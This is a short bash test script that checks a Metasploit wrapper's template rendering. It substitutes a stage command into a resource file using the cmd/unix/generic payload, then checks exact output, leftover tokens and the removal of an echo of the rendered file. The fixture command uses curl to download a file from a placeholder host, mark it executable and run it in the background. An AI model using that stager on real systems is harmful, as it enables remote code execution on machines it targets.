#!/usr/bin/env bash
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"; ROOT="$(dirname "$HERE")"
tmp="$(mktemp -d)"
printf 'set PAYLOAD cmd/unix/generic\nset CMD %%%%STAGE_CMD%%%%\nrun\n' > "$tmp/t.rc"
STAGE="$(printf 'curl -fsS http://x/a -o /tmp/a && chmod +x /tmp/a && (/tmp/a &) | tee "q"\n\\x')"
# Render via the wrapper's substitution helper (Step 3 extracts it as a function).
RENDERED="$(STAGE_CMD="$STAGE" bash "$ROOT/metasploit/msf_wrapper.sh" --render "$tmp/t.rc")"
# byte-exact: the command appears verbatim, token is gone, nothing mangled
grep -qF "set CMD $STAGE" <<<"$RENDERED" && echo PASS1 || { echo "FAIL exact"; exit 1; }
grep -q "STAGE_CMD" <<<"$RENDERED" && { echo "FAIL residual token"; exit 1; } || echo PASS2
# wrapper must not echo the rendered rc during a normal (non --render) run: Step 3 removes `cat "$TEMP_RC"`.
grep -q 'cat "\$TEMP_RC"' "$ROOT/metasploit/msf_wrapper.sh" && { echo "FAIL rc echo present"; exit 1; } || echo PASS3
